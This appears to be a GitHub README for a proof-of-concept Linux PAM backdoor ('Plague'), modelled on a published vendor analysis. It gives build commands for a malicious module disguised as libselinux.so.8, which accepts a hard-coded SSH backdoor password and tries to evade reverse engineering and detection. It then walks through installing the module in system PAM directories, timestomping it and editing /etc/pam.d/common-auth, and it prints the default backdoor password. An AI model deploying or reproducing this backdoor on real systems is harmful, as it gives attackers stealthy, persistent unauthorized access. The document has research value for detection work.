# Plague POC

**“Uh. Mr. The Plague, sir? I think we have a hacker.”**

A simple small POC based on the write up from nextron-systems:

https://www.nextron-systems.com/2025/08/01/plague-a-newly-discovered-pam-based-backdoor-for-linux/

It adds a backdoor password to ssh while also trying to evade RE and shell detection.

## Building

### Dependencies

That error means you’re missing the **PAM development headers** — the file `security/pam_modules.h` comes from the Linux PAM (Pluggable Authentication Modules) dev package, not just the PAM runtime.

On Kali/Debian/Ubuntu, you can install it with:

```bash
sudo apt update
sudo apt install libpam0g-dev build-essential
```

On Fedora/CentOS/RHEL:

```bash
sudo dnf install pam-devel gcc make
```

On Arch:

```bash
sudo pacman -S pambase base-devel
```

On Alpine:

```bash
sudo apk add pam-dev build-base
```

### Compiling

```bash
gcc -std=c99 -fPIC -shared -o build/libselinux.so.8 plague.c -ldl
```

Output would be in build/libselinux.so.8

## Configuration

The following items can be configured from defaults in plague.c:

```
 /*
  * DRBG Constants (defaults but can be changed)
  */
 #define DRBG_A 1103515245
 #define DRBG_C 12345
 #define DRBG_M 2147483648
 #define DRBG_SEED 0xDEADBEEF
 ```

 And you can modify the password:

 ```
  // Default password below is: Mvi4Odm6tld7
 static char encrypted_password[] = {
     0x29, 0xd0, 0xb8, 0x82, 0x51, 0x76, 0x01, 0x3d, 0xd2, 0x0f, 0x33, 0x9f, 0x00
 };
 ```

In order to make things easier, you can use the python script in pass-builder folder to generate the encrypted password.  *If you change DRBG constants, make sure that you match the constants in the python script before creating a new password.*

## Docker

```bash
docker-compose up --build
```

## Deploying

An attacker would place libselinux.so.8 in folder where pam modules are stored, such as:

```bash
# On Kali/Debian/Ubuntu
sudo cp libselinux.so.8 /usr/lib/x86_64-linux-gnu/security/
# or sudo cp libselinux.so.8 /lib/x86_64-linux-gnu/security/

# On Fedora/CentOS/RHEL
sudo cp libselinux.so.8 /usr/lib64/security/

# On Arch
sudo cp libselinux.so.8 /usr/lib/security/

# On Alpine
sudo cp libselinux.so.8 /lib/security/

# Change based on architecture like /usr/lib/aarch64-linux-gnu/security/
```

This might be optional, but make sure permissions are correct:

```bash
# Check permissions
ls -l /usr/lib/x86_64-linux-gnu/security/libselinux.so.8

# Set permissions
sudo chown root:root /usr/lib/x86_64-linux-gnu/security/libselinux.so.8
sudo chmod 644 /usr/lib/x86_64-linux-gnu/security/libselinux.so.8

# Timestomp
sudo touch /usr/lib/x86_64-linux-gnu/security/pam_access.so -r /usr/lib/x86_64-linux-gnu/security/libselinux.so.8
```

An attacker would then modify /etc/pam.d/common-auth:

```bash
# /etc/pam.d/common-auth is imported into /etc/pam.d/sshd

# Plague Backdoor - an attacker adds this line
auth       sufficient     libselinux.so.8

# Original lines remain below
auth       required       pam_unix.so
auth       required       pam_deny.so
```

The attacker then would ssh with their backdoor password. For testing default password is: Mvi4Odm6tld7

Output looks like this in testing:

```bash
└─$ ssh kali@127.0.0.1   
The authenticity of host '127.0.0.1 (127.0.0.1)' can't be established.
ED25519 key fingerprint is SHA256:T2apbEi7nT2BkSneOHcVDjKeXNtb/Tyc9FB5p3SCcdc.
This key is not known by any other names.
Are you sure you want to continue connecting (yes/no/[fingerprint])? yes
Warning: Permanently added '127.0.0.1' (ED25519) to the list of known hosts.
kali@127.0.0.1's password: 

Uh. Mr. The Plague, sir? I think we have a hacker.

Linux linux 6.12.25-arm64 #1 SMP Kali 6.12.25-1kali1 (2025-04-30) aarch64

The programs included with the Kali GNU/Linux system are free software;
the exact distribution terms for each program are described in the
individual files in /usr/share/doc/*/copyright.

Kali GNU/Linux comes with ABSOLUTELY NO WARRANTY, to the extent
permitted by applicable law.
```

